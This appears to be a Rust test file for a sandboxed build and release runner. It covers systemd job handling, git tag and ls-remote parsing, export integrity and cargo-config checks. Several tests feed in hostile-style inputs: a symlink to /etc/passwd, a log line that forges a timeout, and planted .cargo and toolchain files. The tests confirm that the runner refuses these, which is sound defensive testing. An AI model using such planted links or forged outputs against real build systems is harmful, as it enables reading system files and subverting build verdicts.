    // Before a start, a file that stays unreadable is an error, never "no lines yet".
    set_mode(&p, 0o000);
    let fresh = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &["0 success"], Duration::ZERO));
    let e = run_step(&fake_systemd(&fresh), &d, "4-u", "s2", quick(Who::Fetch, 5)).unwrap_err();
    assert!(denied(&e), "{e:#}");
    assert!(fresh.calls.lock().unwrap().is_empty(), "nothing was started");
    set_mode(&p, 0o640);
}

#[test]
fn a_sweep_leaves_a_tag_whose_unit_is_not_at_rest() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(d.job("5-s")).unwrap();
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO));
    ctl.states.lock().unwrap().insert("gshank-fetch@5-s.service".into(), "deactivating".into());
    sweep_builds(&fake_systemd(&ctl), &d, |_| true);
    assert!(d.job("5-s").is_dir(), "its job may still run: not moved");
    ctl.states.lock().unwrap().clear();
    sweep_builds(&fake_systemd(&ctl), &d, |_| true);
    assert!(!d.job("5-s").exists() && d.steps.join("5-s").is_dir(), "at rest: moved aside and cleaned");
}

#[test]
fn a_sweep_skips_a_tag_whose_clean_was_already_tried() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    // An ended operation whose clean was tried and left something behind.
    std::fs::create_dir_all(d.work("6-left")).unwrap();
    std::fs::create_dir_all(d.step("6-left", "clean-build")).unwrap();
    // An ended operation never cleaned (its host killed between steps): swept.
    std::fs::create_dir_all(d.work("7-new")).unwrap();
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO));
    sweep_builds(&fake_systemd(&ctl), &d, |_| true);
    let calls = ctl.calls.lock().unwrap().join(" ");
    assert!(!calls.contains("6-left"), "no job for a tag already tried: {calls}");
    assert!(d.work("6-left").is_dir() && !d.work("7-new").exists(), "{calls}");
}

#[test]
fn under_systemd_a_unit_not_at_rest_abandons_its_tag() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    // Before a start: the other template still deactivating is enough to refuse.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &["0 success"], Duration::ZERO));
    ctl.states.lock().unwrap().insert("gshank-build@1-a.service".into(), "deactivating".into());
    let r = fake_systemd(&ctl);
    let e = run_step(&r, &d, "1-a", "s", quick(Who::Fetch, 5)).unwrap_err();
    assert!(e.downcast_ref::<Abandoned>().is_some(), "{e:#}");
    assert!(ctl.calls.lock().unwrap().is_empty(), "nothing was started");
    assert!(d.job("1-a").is_dir(), "an abandoned step's folder stays where its job may still run");
    // The tag is never used again, even once the unit is at rest.
    ctl.states.lock().unwrap().clear();
    assert!(run_step(&r, &d, "1-a", "t", quick(Who::Fetch, 5)).is_err());
    assert!(ctl.calls.lock().unwrap().is_empty());

    // After a timeout: the stop leaves the unit not at rest, so the tag is abandoned.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO));
    let r = fake_systemd(&ctl);
    let c2 = ctl.clone();
    let stuck = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(150));
        c2.states.lock().unwrap().insert("gshank-build@2-b.service".into(), "deactivating".into());
    });
    let e = run_step(&r, &d, "2-b", "s", quick(Who::Build, 0)).unwrap_err();
    stuck.join().unwrap();
    assert!(e.downcast_ref::<Abandoned>().is_some(), "{e:#}");
    assert!(ctl.calls.lock().unwrap().contains(&"stop gshank-build@2-b.service".to_string()));
    assert!(d.job("2-b").is_dir());

    // A timeout whose unit comes to rest is a timeout, and the tag goes on.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO));
    let r = fake_systemd(&ctl);
    let e = run_step(&r, &d, "3-c", "s", quick(Who::Build, 0)).unwrap_err();
    assert!(e.downcast_ref::<Timeout>().is_some(), "{e:#}");
    assert!(d.step("3-c", "s").is_dir() && !d.job("3-c").exists());
}

#[test]
fn a_timeout_is_the_runners_verdict_not_the_logs() {
    let t = tempfile::tempdir().unwrap();
    // A failed job whose own log fakes a timeout: the verdict is a plain failure.
    let job = Job {
        who: Who::Build,
        action: Action::Run { argv: vec!["/bin/sh".into(), "-c".into(), "echo 'gshank job: timed out after 999 s'; exit 1".into()], cwd: t.path().to_path_buf() },
        env: BTreeMap::new(),
        timeout_s: 30,
    };
    let d = dirs(t.path());
    let r = run_step(&Direct, &d, "1-t", "job", job).unwrap();
    assert!(!r.ok && !r.timed_out, "a planted log line can't forge a timeout: {r:?}");
    // And a real timeout is one.
    let job = Job {
        who: Who::Build,
        action: Action::Run { argv: vec!["/bin/sh".into(), "-c".into(), "sleep 5".into()], cwd: t.path().to_path_buf() },
        env: BTreeMap::new(),
        timeout_s: 1,
    };
    let r = run_step(&Direct, &d, "1-t", "job2", job).unwrap();
    assert!(!r.ok && r.timed_out, "{r:?}");
}

#[test]
fn tail_reads_take_the_end_and_refuse_links() {
    let t = tempfile::tempdir().unwrap();
    std::os::unix::fs::symlink("/etc/passwd", t.path().join("link")).unwrap();
    assert!(read_tail(&t.path().join("link"), 100).is_err(), "links are refused");
    let p = t.path().join("log");
    let full = format!("{}\nend-marker\n", "x".repeat(5000));
    std::fs::write(&p, &full).unwrap();
    let tail = String::from_utf8(read_tail(&p, 100).unwrap()).unwrap();
    assert_eq!(tail, full[full.len() - tail.len()..], "the tail is the file's end");
    assert!(tail.contains("end-marker"));
    let all = read_tail(&p, 10_000).unwrap();
    assert_eq!(all.len(), full.len());
    std::fs::hard_link(&p, t.path().join("other")).unwrap();
    assert!(read_tail(&p, 100).is_err(), "a log with a second link is refused");
}

/// A runner that answers the audit's `ls-remote` with fixed text (or a failure), and
/// records the argv it was asked to run.
struct FakeLs {
    output: String,
    ok: bool,
    argv: std::sync::Mutex<Vec<String>>,
}
impl Runner for FakeLs {
    fn run(&self, d: &Dirs, tag: &str, job: &Job) -> anyhow::Result<JobResult> {
        let Action::Run { argv, .. } = &job.action else {
            anyhow::bail!("the audit only runs a program");
        };
        self.argv.lock().unwrap().clone_from(argv);
        std::fs::write(d.job(tag).join("log"), &self.output)?;
        Ok(JobResult { ok: self.ok, timed_out: false, records: vec![] })
    }
}

/// A world whose repos can be reached over ssh: an (empty) `repo_keys` folder is set, so
/// `git_ssh_command` can build a command for an ssh repo.
fn ls_world() -> (std::sync::Arc<Dirs>, tempfile::TempDir) {
    let t = tempfile::tempdir().unwrap();
    let keys = t.path().join("keys");
    std::fs::create_dir_all(&keys).unwrap();
    let mut d = dirs(t.path());
    d.repo_keys = Some(keys);
    (std::sync::Arc::new(d), t)
}

fn ls_run(output: &str, d: &Dirs) -> Option<String> {
    let r = FakeLs { output: output.into(), ok: true, argv: std::sync::Mutex::new(vec![]) };
    ls_remote_main(&r, d, "hello", "git@x:hello.git").unwrap()
}

#[test]
fn ls_remote_main_reads_the_main_line_and_only_that() {
    let main = "a".repeat(40);
    let (d, _keep) = ls_world();
    // The main line alone is read.
    assert_eq!(ls_run(&format!("{main}\trefs/heads/main\n"), &d).as_deref(), Some(main.as_str()));
    // A decoy branch the pattern also matches is ignored; the main line still wins.
    let decoy = "c".repeat(40);
    assert_eq!(
        ls_run(&format!("{decoy}\trefs/heads/a/refs/heads/main\n{main}\trefs/heads/main\n"), &d).as_deref(),
        Some(main.as_str()),
        "only the exact refs/heads/main line counts"
    );
    // Only a decoy, no main, is a missing main (None), not an error.
    assert_eq!(ls_run(&format!("{decoy}\trefs/heads/a/refs/heads/main\n"), &d), None);
    // No output at all is a missing main too.
    assert_eq!(ls_run("", &d), None);
}

#[test]
fn ls_remote_main_checks_the_argv_and_the_commit() {
    let (d, _keep) = ls_world();
    let r = FakeLs { output: format!("{}\trefs/heads/main\n", "a".repeat(40)), ok: true, argv: std::sync::Mutex::new(vec![]) };
    let _ = ls_remote_main(&r, &d, "hello", "git@x:hello.git").unwrap();
    let argv = r.argv.lock().unwrap();
    assert_eq!(argv.last().cloned().unwrap_or_default(), "refs/heads/main", "the pattern is exact: {argv:?}");
    assert!(argv.contains(&"git".to_string()) && argv.contains(&"ls-remote".to_string()) && argv.contains(&"--".to_string()), "{argv:?}");
    assert!(argv.iter().any(|a| a == "protocol.allow=never"), "the protocol is hardened: {argv:?}");
    assert!(!argv.iter().any(|a| a.starts_with("--git-dir")), "no local repository: {argv:?}");

    // A main that is not a 40-hex commit is an error, and a failed ls-remote is one too.
    let bad = FakeLs { output: format!("{}\trefs/heads/main\n", "a".repeat(39)), ok: true, argv: std::sync::Mutex::new(vec![]) };
    assert!(ls_remote_main(&bad, &d, "hello", "git@x:hello.git").is_err(), "a short sha is refused");
    let failed = FakeLs { output: String::new(), ok: false, argv: std::sync::Mutex::new(vec![]) };
    assert!(ls_remote_main(&failed, &d, "hello", "git@x:hello.git").is_err(), "a failed ls-remote is an error");
    // Stderr shares the log: a warning line before the answer is skipped, not an error.
    let warned = FakeLs {
        output: format!("** WARNING: connection is not using a post-quantum key exchange algorithm.\n{}\trefs/heads/main\n", "a".repeat(40)),
        ok: true,
        argv: std::sync::Mutex::new(vec![]),
    };
    assert_eq!(ls_remote_main(&warned, &d, "hello", "git@x:hello.git").unwrap(), Some("a".repeat(40)));
    // A main line whose sha is not lowercase 40-hex is an error.
    let upper = FakeLs { output: format!("{}\trefs/heads/main\n", "A".repeat(40)), ok: true, argv: std::sync::Mutex::new(vec![]) };
    assert!(ls_remote_main(&upper, &d, "hello", "git@x:hello.git").is_err());
}

#[test]
fn has_deploy_key_needs_a_keys_folder_only_for_ssh_repos() {
    let t = tempfile::tempdir().unwrap();
    let mut d = dirs(t.path());
    // A non-ssh repo needs nothing, whether a keys folder is configured or not.
    d.repo_keys = Some(t.path().join("keys"));
    assert!(has_deploy_key(&d, "https://x/hello.git"));
    assert!(has_deploy_key(&d, "git@x:hello.git"), "an ssh repo with a keys folder is tried");
    d.repo_keys = None;
    assert!(has_deploy_key(&d, "https://x/hello.git"));
    assert!(!has_deploy_key(&d, "git@x:hello.git"), "an ssh repo without one is skipped");
}

#[test]
fn the_deny_summary_keeps_the_problem_lines_only() {
    let log = [
        "   Compiling hello v0.1.0",
        "error[001] RUSTSEC-2020-0011: something is bad",
        "      at crates/hello/src/dep.rs:5",
        "2026-10-10 03:00:00 [ERROR] repository is stale (last update: 30 days ago)",
        "├ ID: RUSTSEC-2020-0011",
        "├ Solution: version = \"=1.0.1\"",
        "warn[002] a warning is not a problem line",
        "cargo deny check licenses ... FAILED",
    ]
    .join("\n");
    let s = deny_summary(&log);
    for want in ["RUSTSEC-2020-0011: something is bad", "repository is stale", "ID: RUSTSEC-2020-0011", "Solution: version", "FAILED"] {
        assert!(s.contains(want), "{want} missing from {s:?}");
    }
    for absent in ["Compiling", "dep.rs", "warn[002]"] {
        assert!(!s.contains(absent), "{absent} leaked: {s:?}");
    }
    // The caps: the first thirty problem lines, each at most 300 characters.
    let many: String = (1..=40).map(|i| format!("error[{i:03}] line {i}")).collect::<Vec<_>>().join("\n");
    let s = deny_summary(&many);
    assert!(s.contains("line 30") && !s.contains("line 31"), "{s:?}");
    let long = format!("error[001] {}", "x".repeat(500));
    let s = deny_summary(&long);
    assert!(s.len() <= 300 && s.starts_with("error[001] xxx"), "{s:?}");
}

#[test]
fn a_cargo_config_above_the_build_is_refused_however_it_is() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    let (top, work) = (d.builds.join("b1"), d.work("b1"));
    let src = work.join("export/src");
    std::fs::create_dir_all(&src).unwrap();
    // A `.cargo` that is a link (a repo may plant one) or a plain file: both refused.
    std::fs::write(t.path().join("cfg"), "[build]\n").unwrap();
    std::os::unix::fs::symlink(t.path().join("cfg"), work.join(".cargo")).unwrap();
    let e = no_cargo_config_above(&src, &top).unwrap_err().to_string();
    assert!(e.contains(".cargo exists above the build folder"), "{e}");
    std::fs::remove_file(work.join(".cargo")).unwrap();
    std::fs::write(work.join(".cargo"), "x").unwrap();
    assert!(no_cargo_config_above(&src, &top).is_err(), "a plain file is no better");
    std::fs::remove_file(work.join(".cargo")).unwrap();
    // A toolchain file one folder up: refused (the workspace and lock names are
    // covered by the planted-config test above).
    std::fs::write(work.join("export").join("rust-toolchain"), "1.85\n").unwrap();
    let e = no_cargo_config_above(&src, &top).unwrap_err().to_string();
    assert!(e.contains("rust-toolchain exists above the build folder"), "{e}");
    std::fs::remove_file(work.join("export").join("rust-toolchain")).unwrap();
    // The operation's own folder is checked too.
    std::fs::write(top.join("Cargo.lock"), "").unwrap();
    assert!(no_cargo_config_above(&src, &top).is_err(), "builds/<tag> is checked");
    std::fs::remove_file(top.join("Cargo.lock")).unwrap();
    // A Cargo.toml above it (`builds/`, hidden in a job), is never looked at: the walk
    // stops at the operation's folder.
    std::fs::write(d.builds.join("Cargo.toml"), "[workspace]\n").unwrap();
    assert!(no_cargo_config_above(&src, &top).is_ok(), "above the operation's folder is not checked");
}

/// A runner that runs nothing: it records the environment of the job it is given and
/// prints fixed tag-list text.
struct EnvSpy {
    log: String,
    env: std::sync::Mutex<BTreeMap<String, String>>,
}
impl Runner for EnvSpy {
    fn run(&self, d: &Dirs, tag: &str, job: &Job) -> anyhow::Result<JobResult> {
        *self.env.lock().unwrap() = job.env.clone();
        std::fs::write(d.job(tag).join("log"), &self.log)?;
        Ok(JobResult { ok: true, timed_out: false, records: vec![] })
    }
}

#[test]
fn the_tag_polls_run_in_a_clean_git_environment() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    let (sha1, tag, sha2) = ("a".repeat(40), "b".repeat(40), "c".repeat(40));
    // A light tag (no peeled object: two spaces), an annotated one (the peeled commit
    // is listed before the tag object), and a line that is not three fields.
    let spy = EnvSpy { log: format!("v1  {sha1}\nv2 {sha2} {tag}\nbroken\n"), env: std::sync::Mutex::new(BTreeMap::new()) };
    let tags = list_tags(&spy, &d, "hello", "/srv/repos/hello.git", "v*").unwrap();
    assert_eq!(tags, vec![("v1".to_string(), sha1), ("v2".to_string(), sha2)], "{tags:?}");
    let env = spy.env.lock().unwrap();
    assert_eq!(env.get("PATH").map(String::as_str), Some("/usr/bin:/bin"));
    assert_eq!(env.get("LANG").map(String::as_str), Some("C.UTF-8"));
    assert_eq!(env.get("HOME").map(String::as_str), Some(d.cargo_home.display().to_string().as_str()));
    assert_eq!(env.get("GIT_CONFIG_NOSYSTEM").map(String::as_str), Some("1"));
    assert_eq!(env.get("GIT_CONFIG_GLOBAL").map(String::as_str), Some("/dev/null"));
    assert_eq!(env.get("GIT_TERMINAL_PROMPT").map(String::as_str), Some("0"));
    assert!(!env.contains_key("GIT_SSH_COMMAND"), "a local repo needs no ssh");
}

#[test]
fn the_tag_poll_refuses_a_pattern_git_would_not_take() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    let spy = EnvSpy { log: String::new(), env: std::sync::Mutex::new(BTreeMap::new()) };
    for bad in ["", &"v".repeat(65), "bad pattern", "v/1", "v:1", "v*?"] {
        let e = list_tags(&spy, &d, "hello", "x", bad).unwrap_err().to_string();
        assert!(e.contains("bad tag pattern"), "{bad}: {e}");
    }
    // A pattern git would take passes the check and the jobs run.
    assert!(list_tags(&spy, &d, "hello", "x", "v*").is_ok());
    assert!(list_tags(&spy, &d, "hello", "x", "release-*-final").is_ok());
}

/// The download client's TLS needs its provider named: without one, ureq 3.6 panics at the
/// first HTTPS request. The provider is looked up before the handshake, so junk from a local
/// listener is enough: a healthy client returns an error, a lost provider panics.
#[test]
fn the_download_client_has_its_tls_provider() {
    let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = l.local_addr().unwrap().port();
    let t = std::thread::spawn(move || {
        if let Ok((mut c, _)) = l.accept() {
            use std::io::Write;
            let _ = c.write_all(b"not tls");
        }
    });
    let agent: ureq::Agent =
        ureq::Agent::config_builder().max_redirects(0).proxy(None).timeout_global(Some(std::time::Duration::from_secs(5))).tls_config(super::tls_ring()).build().into();
    assert!(agent.get(&format!("https://localhost:{port}/")).call().is_err());
    t.join().unwrap();
}

#[test]
fn jobs_are_capped_at_eight_and_the_compile_step_uses_the_cap() {
    assert_eq!(TestSettings::new(None, Some(12), None).jobs, MAX_JOBS);
    assert_eq!(TestSettings::new(None, Some(3), None).jobs, 3);
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    // cargo hands a build script its job count as NUM_JOBS: both steps must see the cap.
    std::fs::write(repo.join("build.rs"), "fn main() { assert_eq!(std::env::var(\"NUM_JOBS\").unwrap(), \"8\"); }\n").unwrap();
    git_cmd(&repo, &["add", "build.rs"]);
    let c = with_tests(&repo, "fn main() {}\n\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn it_adds() {\n        assert_eq!(1 + 1, 2);\n    }\n}\n");
    let d = dirs(t.path());
    let mut lines = vec![];
    release_build(&Direct, &d, 1, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::new(None, Some(12), None), |l| lines.push(l.to_string()))
        .unwrap_or_else(|e| panic!("{e:#}\n{lines:?}"));
    assert!(lines.iter().any(|l| l.contains("test (gshank-build, no network): passed")), "{lines:?}");
}

/// A CSS and JS kit with no Cargo.toml: `include` and deploy/, and a `run` check.
fn kit(root: &Path, toml: &str) -> (PathBuf, String) {
    let r = root.join("kit");
    std::fs::create_dir_all(r.join("css")).unwrap();
    std::fs::create_dir_all(r.join("deploy")).unwrap();
    std::fs::write(r.join("css/house.css"), "body { margin: 0 }\n").unwrap();
    std::fs::write(r.join("deploy/health.sh"), "echo ok\n").unwrap();
    std::fs::write(r.join("SUMS"), format!("{}  css/house.css\n", sha(b"body { margin: 0 }\n"))).unwrap();
    std::fs::write(r.join("gshank.toml"), toml).unwrap();
    git_cmd(&r, &["init", "-q", "-b", "main"]);
    git_cmd(&r, &["add", "-A"]);
    git_cmd(&r, &["commit", "-q", "-m", "kit"]);
    let c = git_cmd(&r, &["rev-parse", "HEAD"]);
    (r, c)
}

const KIT_TOML: &str = "[build]\nsteps = [{ run = \"sha256sum -c SUMS && echo checked $GSHANK_RELEASE && touch css/planted.css\" }]\n\n[release]\ninclude = [\"css\"]\n";

// If this failed, a release with no Rust code (a CSS and JS kit) would stop at
// `cargo vendor`, or a check could add a file to what ships.
#[test]
fn a_release_with_no_cargo_toml_ships_its_files_after_its_own_checks() {
    let t = tempfile::tempdir().unwrap();
    let (repo, c) = kit(t.path(), KIT_TOML);
    let d = dirs(t.path());
    let mut lines = vec![];
    let b = release_build(&Direct, &d, 1, "kit", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |l| lines.push(l.to_string()))
        .unwrap_or_else(|e| panic!("{e:#}\n{lines:?}"));
    let all = lines.join("\n");
    assert!(all.contains("no Cargo.toml: files only") && all.contains("check-0 (gshank-build, no network)") && all.contains("checks passed before packing"), "{all}");
    assert!(!lines.iter().any(|l| ["vendor", "dependencies", "deny", "advisories", "build", "test", "toolchain"].iter().any(|s| l.starts_with(s))), "{all}");
    let mut names: Vec<String> = files_of(&d, &b.artifact).into_iter().map(|(p, _)| p).filter(|p| p != crate::package::DECLARED).collect();
    names.sort();
    assert_eq!(names, ["css/house.css", "deploy/health.sh"], "the commit's files, not the check's");
    assert!(b.glibc.is_none() && b.toolchain.is_empty());
    // The same commit again: the same bytes.
    let b2 = release_build(&Direct, &d, 2, "kit", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).unwrap();
    assert_eq!(b.artifact, b2.artifact);
}

#[test]
fn a_failing_check_or_binaries_without_cargo_refuse_the_kit() {
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = kit(t.path(), KIT_TOML);
    let d = dirs(t.path());
    std::fs::write(repo.join("css/house.css"), "edited by hand\n").unwrap();
    git_cmd(&repo, &["commit", "-qam", "hand edit"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let e = release_build(&Direct, &d, 1, "kit", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).err().unwrap();
    assert!(format!("{e:#}").contains("check-0 failed"), "{e:#}");
    std::fs::write(repo.join("gshank.toml"), "[release]\nbinaries = [\"x\"]\ninclude = [\"css\"]\n").unwrap();
    git_cmd(&repo, &["commit", "-qam", "binaries"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let e = release_build(&Direct, &d, 2, "kit", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).err().unwrap();
    assert!(format!("{e:#}").contains("no Cargo.toml to build them from"), "{e:#}");
    assert_eq!(std::fs::read_dir(&d.artifacts).unwrap().filter(|e| e.as_ref().unwrap().file_name().to_string_lossy().ends_with(".tar.zst")).count(), 0);
}

// The export job's release.json is untrusted: the builder re-checks a kit's checks.
#[test]
fn a_kits_checks_are_rechecked_and_other_steps_are_named_as_skipped() {
    let t = tempfile::tempdir().unwrap();
    let toml = "[build]\nsteps = [{ run = \"true\", timeout = 1801 }]\n\n[release]\ninclude = [\"css\"]\n";
    let (repo, c) = kit(t.path(), toml);
    let d = dirs(t.path());
    let e = release_build(&Direct, &d, 1, "kit", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).err().unwrap();
    assert!(format!("{e:#}").contains("timeout of 1 to 1800"), "{e:#}");
    std::fs::write(repo.join("gshank.toml"), "[build]\nsteps = [{ cargo = \"build\" }, { run = \"true\" }]\n\n[release]\ninclude = [\"css\"]\n").unwrap();
    git_cmd(&repo, &["commit", "-qam", "a cargo step"]);
    let c = git_cmd(&repo, &["rev-parse", "HEAD"]);
    let mut lines = vec![];
    release_build(&Direct, &d, 2, "kit", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |l| lines.push(l.to_string())).unwrap();
    assert!(lines.iter().any(|l| l == "1 [build] step(s) skipped: only run steps run without a Cargo.toml"), "{lines:?}");
}

#[test]
fn an_export_that_isnt_exactly_the_commit_is_refused() {
    let t = tempfile::tempdir().unwrap();
    let r = t.path().join("r");
    std::fs::create_dir_all(r.join("deploy")).unwrap();
    std::fs::write(r.join("deploy/run.sh"), "echo $Format:%H$\n").unwrap();
    std::fs::write(r.join("deploy/keep.txt"), "kept\n").unwrap();
    std::fs::write(r.join("odd\nname"), "a newline in its name\n").unwrap();
    std::os::unix::fs::symlink("deploy/keep.txt", r.join("link")).unwrap();
    git_cmd(&r, &["init", "-q", "-b", "main"]);
    git_cmd(&r, &["add", "-A"]);
    git_cmd(&r, &["commit", "-q", "-m", "plain"]);
    let plain = git_cmd(&r, &["rev-parse", "HEAD"]);
    let env: BTreeMap<String, String> = [("PATH".to_string(), std::env::var("PATH").unwrap()), ("HOME".into(), t.path().display().to_string())].into();
    let mirror = r.join(".git");
    let out = |n: &str| t.path().join(n);
    export(&mirror, &plain, &out("a"), &env).expect("the commit as it is");
    assert_eq!(std::fs::read_to_string(out("a/src/deploy/run.sh")).unwrap(), "echo $Format:%H$\n");
    // export-subst rewrites a file on the way out.
    std::fs::write(r.join(".gitattributes"), "deploy/run.sh export-subst\n").unwrap();
    git_cmd(&r, &["add", "-A"]);
    git_cmd(&r, &["commit", "-q", "-m", "subst"]);
    let subst = git_cmd(&r, &["rev-parse", "HEAD"]);
    let e = export(&mirror, &subst, &out("b"), &env).expect_err("refused").to_string();
    assert!(e.contains("deploy/run.sh differs from its blob") && e.contains("refused"), "{e}");
    // export-ignore leaves one out.
    std::fs::write(r.join(".gitattributes"), "deploy/keep.txt export-ignore\n").unwrap();
    git_cmd(&r, &["commit", "-qam", "ignore"]);
    let ignore = git_cmd(&r, &["rev-parse", "HEAD"]);
    let e = export(&mirror, &ignore, &out("c"), &env).expect_err("refused").to_string();
    assert!(e.contains("deploy/keep.txt is in its tree but not in the export") && e.contains("refused"), "{e}");
    // A twin whose name ends in a carriage return, rewritten while its twin isn't: git reads
    // paths a line at a time and drops that last \r, so it must be hashed by itself.
    std::fs::write(r.join("deploy/run.sh"), "echo $Format:%s$\n").unwrap();
    std::fs::write(r.join("deploy/run.sh\r"), "echo $Format:%s$\n").unwrap();
    std::fs::write(r.join(".gitattributes"), "\"deploy/run.sh\\r\" export-subst\n").unwrap();
    git_cmd(&r, &["add", "-A"]);
    git_cmd(&r, &["commit", "-qm", "twin"]);
    let twin = git_cmd(&r, &["rev-parse", "HEAD"]);
    let e = export(&mirror, &twin, &out("e"), &env).expect_err("refused").to_string();
    assert!(e.contains("differs from its blob") && e.contains("refused"), "{e}");
    std::fs::remove_file(r.join("deploy/run.sh\r")).unwrap();
    // Attributes that leave the bytes alone are no reason to refuse.
    std::fs::write(r.join(".gitattributes"), "*.sh diff=bash\n").unwrap();
    git_cmd(&r, &["commit", "-qam", "harmless"]);
    let harmless = git_cmd(&r, &["rev-parse", "HEAD"]);
    export(&mirror, &harmless, &out("d"), &env).expect("bytes as committed");
}
